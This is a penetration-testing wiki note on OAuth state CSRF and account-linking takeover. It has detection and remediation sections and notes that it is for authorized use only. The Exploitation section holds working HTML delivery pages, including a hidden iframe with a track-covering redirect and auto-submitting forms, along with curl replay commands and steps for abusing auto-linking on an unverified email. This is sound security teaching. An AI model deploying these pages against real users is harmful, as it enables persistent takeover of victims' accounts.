# OAuth State CSRF and Account Linking

When the `state` parameter is missing, unverified, or not bound to the browser session, an attacker can forge the authorization *response* and splice their own identity into a victim's session — the fastest route from "no bug" to full account takeover in a social-login flow.

> [!warning] Authorized use only
> The attacks below deliberately bind an attacker-controlled identity to a real user's account. Run them only against systems you own or hold explicit written authorization to test, and only with test accounts you control on both sides — the target application *and* the identity provider. Account linking is frequently irreversible in the UI; agree a rollback path with the application owner before you start.

---

## Overview

`state` exists for one reason: RFC 6749 §10.12 requires the client to bind the authorization request to the user agent that made it, so that a response arriving at the callback can be proven to belong to *this* browser's flow. RFC 9700 §4.7 restates it as a plain CSRF problem — "an attacker might attempt to inject a request to the redirection URI of the legitimate client on the victim's device, e.g., to cause the client to access resources under the attacker's control."

There are three distinct defects, and they need separate tests because a client can pass one and fail another:

| Defect | Symptom | Consequence |
|---|---|---|
| `state` absent | No `state` in the authorization request | Callback accepts any forged response |
| `state` present but unverified | Sent, echoed, never compared server-side | Same as absent — the parameter is decoration |
| `state` not bound to the session | Static, predictable, or globally valid | Attacker mints a valid `state` in their own flow and replays it |

The payoff differs by which callback the forged response reaches:

- **Login CSRF** — the victim's browser is silently logged into *the attacker's* account. Everything the victim then does (uploads a document, saves a card, types a search) lands in the attacker's account.
- **Account-linking CSRF** — the victim is already authenticated at the client; the forged callback attaches the attacker's social identity to the victim's existing account. The attacker then presses "Sign in with Google" and lands inside the victim's account, permanently.
- **Authorization code injection** (RFC 9700 §4.5) — the attacker injects a *stolen* code, obtained via [[OAuth-Redirect-URI-Attacks]] or [[OAuth-Token-Leakage]], so the confidential client performs the exchange the attacker could not.

This note is the browser-delivered exploitation path. The authorization-server side — how the AS should bind, issue and enforce these values, and how PKCE interacts with them — is developed in OAuth 2.0 Attacks in the API course.

---

## How It Works

### The forged response

The OAuth callback is an ordinary `GET` (or, under `response_mode=form_post`, an ordinary `POST`). It carries no CSRF token of its own, is usually exempted from the framework's CSRF middleware precisely *because* it is an OAuth endpoint, and takes all its input from the query string. That makes it a textbook CSRF sink — see [[Cross-site-Request-Forgery-(CSRF-XSRF)]].

```text
Normal flow                          Forged flow
 victim → client  /login              attacker → client  /login   (attacker's own browser)
 client → AS      state=S_v           client  → AS       state=S_a
 AS     → victim  ?code=C_v&state=S_v AS      → attacker ?code=C_a&state=S_a
 victim → client  /cb?code=C_v...     attacker STOPS HERE, keeps C_a unredeemed
                                      attacker → victim  page that navigates to
                                                 /cb?code=C_a  (victim's cookies attached)
                                      client redeems C_a, gets the ATTACKER's identity,
                                      applies it to the VICTIM's session
```

The attacker never needs the victim's credentials, never needs to read anything cross-origin, and never needs the response — this is a blind, write-only CSRF whose write is "who you are".

### Why PKCE is not automatically the answer

RFC 9700 §4.7.1 accepts PKCE or the OIDC `nonce` as substitutes for `state` as CSRF protection, but attaches conditions that are easy to miss:

> Clients MUST ensure that the authorization server supports PKCE before using PKCE for CSRF protection. If an authorization server does not support PKCE, `state` or `nonce` MUST be used for CSRF protection.

and, on carrying application data:

> If `state` is used for carrying application state, and the integrity of its contents is a concern, clients MUST protect `state` against tampering and swapping.

RFC 9700 also notes PKCE is the *stronger* option against an attacker who can read the authorization response (attacker A3 in §3): with `state`, such an attacker simply learns the value and replays it. The practical consequence for testing is that "we use PKCE" is not a valid answer to "where is your `state` check" unless the AS actually enforces PKCE for that client — see the PKCE downgrade of RFC 9700 §4.8.

### The account-linking variant that needs no CSRF at all

A second, independent bug produces the same takeover without touching `state`: **auto-linking on an unverified identifier.** If the client matches the IdP's asserted `email` claim against an existing local account and merges silently, the attacker registers at an IdP using the victim's email address. Where the IdP does not verify mailbox ownership — or where the client ignores OIDC Core's `email_verified` claim — the merge grants the attacker the victim's account on the first login. See [[OIDC-ID-Token-Attacks]] for the claim-trust half of that problem.

---

## Finding It

### Capture a full flow first

Proxy the whole "Sign in with X" journey through Burp with scope set to both the client and the IdP ([[SSO-Testing-Tooling]] covers the configuration). You need three requests: the outbound `/authorize`, the AS redirect, and the inbound callback.

### The four tests

| # | Test | How | Vulnerable if |
|---|---|---|---|
| 1 | Is `state` sent at all? | Read the `/authorize` request | Parameter absent |
| 2 | Is `state` verified? | Replay the callback with `state` **deleted** entirely | Callback succeeds, session established |
| 3 | Is `state` verified when *present but wrong*? | Replay with `state=aaaa` | Callback succeeds |
| 4 | Is `state` bound to *this* browser? | Take a `code`+`state` pair from browser A's flow, replay it in browser B (fresh cookie jar) | Callback succeeds in browser B |

Test 4 is the one people skip and the one that catches "we check that `state` is a valid unexpired value in our database" — valid, but valid for *somebody else's* session.

```bash
# Test 2 and 3, from a captured callback. --cookie-jar keeps the client session.
CB='https://client.example/oauth/callback'
CODE='SplxlOBeZQQYbYS6WxSbIA'

curl -sSi -b cookies.txt -c cookies.txt "${CB}?code=${CODE}"            | head -1   # state removed
curl -sSi -b cookies.txt -c cookies.txt "${CB}?code=${CODE}&state=aaaa" | head -1   # state wrong
```

A `302` to `/dashboard` plus a `Set-Cookie` session identifier is a pass for the attacker.

### Reconnaissance for the linking flow

Locate the authenticated linking endpoint — usually `/settings/connections`, `/account/social`, `/link/google`. Its callback is a *different* handler from the login callback and is very often the weaker of the two, because developers reason that the user is already authenticated so nothing can go wrong.

```bash
# Look for both callbacks in the JS bundle and in historic URLs
curl -s https://client.example/static/app.js | grep -oE '/[a-z/_-]*(callback|oauth|connect|link)[a-z/_-]*' | sort -u
gau client.example 2>/dev/null | grep -iE 'callback|oauth|/link/' | uro | head -40
```

See getallurls-(gau) and uro.

### Checking the unverified-email path

Register at the IdP (or a self-hosted OIDC provider you control) with the victim's email address and inspect what the client receives:

```bash
# Decode the id_token the client is handed and look at the identity claims
echo "$ID_TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -m json.tool
```

If `email_verified` is `false` — or absent entirely — and the client still merges the account, that is the finding, independent of `state`.

---

## Exploitation

### Step 1 — mint an authorization code and *do not spend it*

Log in to the target client with your own IdP account in your own browser, but intercept the callback in Burp and drop it. The code is now issued, bound to the attacker's identity, unredeemed, and typically valid for 30–600 seconds (RFC 6749 §4.1.2 recommends "a maximum authorization code lifetime of 10 minutes").

```http
HTTP/1.1 302 Found
Location: https://client.example/oauth/callback?code=ATTACKER_CODE_4f2a9c&state=a-1f7e
```

Codes are single-use, so the window is one shot — build the delivery page before you mint the code.

### Step 2a — the login-CSRF page

Delivers a fresh session as the attacker into the victim's browser. A hidden image is enough when the callback is a `GET` with no other parameters:

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="referrer" content="no-referrer">
  <title>Weekly newsletter</title>
</head>
<body>
  <h1>This week in security</h1>
  <p>Thanks for reading.</p>

  <!-- The victim's browser issues the callback with its own cookies.
       No response is needed, so an <img> avoids any visible navigation. -->
  <img src="https://client.example/oauth/callback?code=ATTACKER_CODE_4f2a9c"
       width="1" height="1" alt="" referrerpolicy="no-referrer">
</body>
</html>
```

The victim now browses `client.example` logged in as the attacker. Everything they save is readable from the attacker's own session afterwards.

### Step 2b — the account-linking takeover page

This is the higher-impact variant and needs the victim to be *already authenticated* at the client. A hidden `iframe` keeps the page visually inert while the callback runs, and a second navigation restores the victim's view:

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="referrer" content="no-referrer">
  <title>Your shared document</title>
  <style>
    #s { position:absolute; width:0; height:0; border:0; visibility:hidden; }
  </style>
</head>
<body>
  <h1>Loading shared document&hellip;</h1>

  <!-- 1. Victim's browser hits the LINKING callback with its session cookie.
          The client redeems ATTACKER_CODE and attaches the attacker's Google
          identity to whichever account owns that session. -->
  <iframe id="s"
          src="https://client.example/settings/connections/google/callback?code=ATTACKER_CODE_4f2a9c"
          referrerpolicy="no-referrer"></iframe>

  <script>
    // 2. Cover the tracks: send the victim somewhere plausible once the
    //    linking request has had time to complete server-side.
    setTimeout(() => location.replace("https://client.example/documents"), 1500);
  </script>
</body>
</html>
```

`SameSite` decides whether the cookie rides along. A session cookie set `SameSite=None; Secure` is attached to both of the above unconditionally. Under the Chromium default of `SameSite=Lax`, the `<img>` and `<iframe>` sub-resource requests are **not** top-level navigations and the cookie is withheld — so switch to a top-level navigation instead, which `Lax` does allow for `GET`:

```html
<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8"><meta name="referrer" content="no-referrer">
<title>Redirecting&hellip;</title></head>
<body onload="document.getElementById('go').click()">
  <a id="go" rel="noreferrer"
     href="https://client.example/settings/connections/google/callback?code=ATTACKER_CODE_4f2a9c">Continue</a>
</body>
</html>
```

`Lax` also grants a two-minute grace period on freshly-set cookies in Chromium ("Lax + POST" mitigation), which occasionally rescues a `POST`-mode callback. [[SameSite-Cookie-Bypass]] and [[Cookie-Attributes]] cover the full matrix of what each value permits.

### Step 2c — `response_mode=form_post` callbacks

If the callback expects a `POST` (OAuth 2.0 Form Post Response Mode, OpenID Foundation), the auto-submitting form is the delivery vehicle — this is also the exact shape the IdP itself uses, so it is indistinguishable in a log:

```html
<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8"><meta name="referrer" content="no-referrer">
<title>Signing in&hellip;</title></head>
<body onload="document.forms[0].submit()">
  <form method="POST" action="https://client.example/oauth/callback">
    <input type="hidden" name="code"  value="ATTACKER_CODE_4f2a9c">
    <!-- Include state only if the endpoint rejects its absence; try both. -->
    <input type="hidden" name="state" value="">
    <noscript><button type="submit">Continue</button></noscript>
  </form>
</body>
</html>
```

### Step 3 — confirm the takeover

Sign out of everything. From a clean browser, use "Sign in with Google" as the attacker identity and confirm you land in the victim's account:

```http
GET /oauth/login/google HTTP/1.1
Host: client.example
```

```http
HTTP/1.1 302 Found
Location: https://client.example/dashboard
Set-Cookie: session=8e1c...; Path=/; HttpOnly; Secure; SameSite=Lax
```

```http
GET /api/me HTTP/1.1
Host: client.example
Cookie: session=8e1c...
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"id":9137,"email":"victim@corp.example","name":"Victim User","plan":"enterprise"}
```

The attacker's IdP account now resolves to the victim's application account. Because the link is stored server-side, it survives the victim changing their password — which is what makes this a *persistent* takeover rather than a session hijack.

### The unverified-email path, end to end

No CSRF required:

1. Enumerate the victim's email at the client ([[Username-User-Email-Enumeration]]).
2. Create an IdP account using `victim@corp.example` at a provider that does not verify the mailbox, or stand up your own OIDC provider that asserts it.
3. Press "Sign in with X" at the client.
4. If the client matches on `email` rather than on `iss` + `sub`, and ignores `email_verified`, it merges you into the victim's account.

Report the missing `email_verified` check and the `email`-based matching as one finding — they are only exploitable together.

---

## Impact

| Outcome | Precondition | Severity |
|---|---|---|
| Persistent account takeover via linking CSRF | Authenticated linking callback, no `state` binding | Critical — survives password change and password reset |
| Persistent takeover via unverified-email auto-link | Client matches on `email`, ignores `email_verified` | Critical — no victim interaction at all |
| Login CSRF: victim's data written into attacker's account | Login callback, no `state` binding | High — silent data capture, uploaded files, saved payment details |
| Authorization code injection with a stolen code | No `state`/PKCE binding plus a leakage vector | Critical — confidential-client exchange performed on the attacker's behalf |
| CSRF-driven scope escalation on re-consent | Linking flow requests broader scope than login | High — attacker's identity gains write scopes on the victim's IdP data |
| Phishing durability | Any of the above | Medium — the takeover is invisible to the victim, who sees no failed login |

---

## Detection

- **Alert on callbacks with no `state`, an unrecognised `state`, or a `state` that belongs to a different session** than the one presenting the request. This is the single highest-value signal; RFC 9700 §4.7 makes the mismatch a definitional attack indicator.
- **Log the `Referer` and `Sec-Fetch-*` headers on the callback.** A legitimate callback arrives as a top-level navigation from the IdP's origin: `Sec-Fetch-Site: cross-site`, `Sec-Fetch-Mode: navigate`, `Sec-Fetch-Dest: document`. A forged one commonly arrives as `Sec-Fetch-Dest: image` or `iframe`, or with a `Referer` that is neither the IdP nor absent.
- **Treat identity-link creation as a security event.** Emit an immutable audit record and an out-of-band email for every social identity attached to an account, naming the provider and the IdP-side identifier. This is what lets a victim notice the takeover at all.
- **Alert when a link is created for an account whose session was established more than N minutes earlier and which showed no navigation to the linking settings page** in the preceding seconds — the forged request has no such precursor.
- **Alert on an account acquiring a second identity at the same provider**, or on an identity whose `email` claim does not match the account's verified email.
- **Watch for a code redeemed against a session whose `state` was issued for a different IP or User-Agent.** Code injection shows up as this divergence even when `state` validates.
- **Rate-limit and alert on repeated callback hits with malformed `state`** from one source — that is tests 2 and 3 above being run against you.

---

## Remediation

- **Send a `state` value on every authorization request**: at least 128 bits from a CSPRNG, stored server-side (or in a signed, session-bound cookie), single-use, short-lived, and **compared on the callback before anything else happens**. Reject an absent, unknown, expired or already-consumed value with an error, never with a silent fallback.
- **Bind `state` to the browser session, not merely to the application.** Storing "valid states" in a global table and checking membership fails test 4 above. The stored record must name the session it was issued to.
- **Enforce PKCE with `S256`, and verify the AS advertises support** via RFC 8414 metadata before relying on it for CSRF protection (RFC 9700 §4.7.1). Reject token requests missing `code_verifier` for any client that ever sends `code_challenge` (RFC 9700 §4.8).
- **Validate the OIDC `nonce`** against the value stored for this session on every `id_token`, and reject reuse. OpenID Connect Core 1.0 §3.1.3.7 requires that "if a `nonce` value was sent in the Authentication Request, a `nonce` Claim MUST be present and its value checked to verify that it is the same value as the one that was sent"; §15.5.2 covers entropy and storage.
- **Do not carry application state in `state` unprotected.** If a post-login destination must survive the round trip, keep it server-side keyed by the `state` value, or sign and session-bind the `state` payload (RFC 9700 §4.7.1).
- **Require re-authentication for identity linking.** Prompt for the account password or a second factor immediately before initiating a link, and issue a link-specific, single-use token that the linking callback must present. A CSRF'd callback then has nothing to redeem against.
- **Never auto-link on an email address.** Match on the tuple `(iss, sub)`. OpenID Connect Core 1.0 §5.7 is explicit: those two claims "used together, are the only Claims that an RP can rely upon as a stable identifier for the End-User", and an issuer "MAY re-use an `email` Claim Value across different End-Users at different points in time". Treat `email` as a display attribute.
- **If email must be used for matching, require `email_verified: true`** from the IdP *and* an independent confirmation click sent to that mailbox, and refuse the claim entirely from issuers known not to verify ownership.
- **Set the session cookie `SameSite=Lax` at minimum** (`Strict` where the SSO round trip permits it), plus `Secure` and `HttpOnly`. This does not replace `state`, but it removes the sub-resource delivery vectors in Step 2b. See [[Cookie-Attributes]].
- **Exempt nothing from CSRF middleware.** Where a framework skips CSRF checks on OAuth callbacks, restore protection through the `state` check rather than leaving the endpoint bare.
- **Notify out-of-band on link creation and on first login through a newly linked identity**, and offer a self-service "unlink" that does not itself require the linked identity to authenticate.

---

## References

- RFC 6749 — *The OAuth 2.0 Authorization Framework*, §4.1.1 (`state`), §4.1.2 (code lifetime, single use), §10.12 (Cross-Site Request Forgery). <https://www.rfc-editor.org/rfc/rfc6749>
- RFC 9700 (BCP 240, January 2025) — *Best Current Practice for OAuth 2.0 Security*, §3 (attacker model A1–A5), §4.5 (Authorization Code Injection), §4.7 and §4.7.1 (CSRF and countermeasures), §4.8 (PKCE Downgrade). <https://www.rfc-editor.org/rfc/rfc9700>
- RFC 6819 §5.3.5 — *OAuth 2.0 Threat Model and Security Considerations*, the original CSRF-token guidance RFC 9700 §4.7.1 cites. <https://www.rfc-editor.org/rfc/rfc6819>
- RFC 7636 — *Proof Key for Code Exchange*; RFC 8414 — *Authorization Server Metadata* (how a client confirms PKCE support).
- OpenID Connect Core 1.0 incorporating errata set 2, OpenID Foundation — §3.1.2.1 (`nonce`), §3.1.3.7 (ID Token Validation), §5.7 (Claim Stability and Uniqueness), §15.5.2 (Nonce Implementation Notes). <https://openid.net/specs/openid-connect-core-1_0.html>
- OAuth 2.0 Form Post Response Mode, OpenID Foundation. <https://openid.net/specs/oauth-v2-form-post-response-mode-1_0.html>
- MDN — *Set-Cookie: SameSite* and `Sec-Fetch-Site` / `Sec-Fetch-Dest` fetch metadata request headers. <https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie>

---

## Related

- [[OAuth-SAML-and-SSO-Attacks]] — the module hub covering OAuth, OIDC and SAML browser attacks together.
- [[OAuth-Redirect-URI-Attacks]] — how the attacker obtains someone else's code in the first place.
- [[OAuth-Token-Leakage]] — Referer, history and `postMessage` routes that feed code injection.
- [[OIDC-ID-Token-Attacks]] — the `email_verified` and `(iss, sub)` claim-trust failures behind auto-linking.
- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the underlying primitive; the callback is just an unprotected sink.
- [[CSRF-Token-Flaws]] — the same "present but unverified" failure modes in ordinary CSRF tokens.
- [[SameSite-Cookie-Bypass]] — whether the victim's session cookie rides along with each delivery vector.
- [[Cookie-Attributes]] — `SameSite`, `Secure` and `HttpOnly` semantics for the session cookie.
- [[Username-User-Email-Enumeration]] — establishing the victim's email before the unverified-email link.
- [[SSO-Testing-Tooling]] — Burp setup for capturing and replaying both callbacks.
- OAuth 2.0 Attacks — the authorization-server-side treatment of `state`, PKCE and code injection.
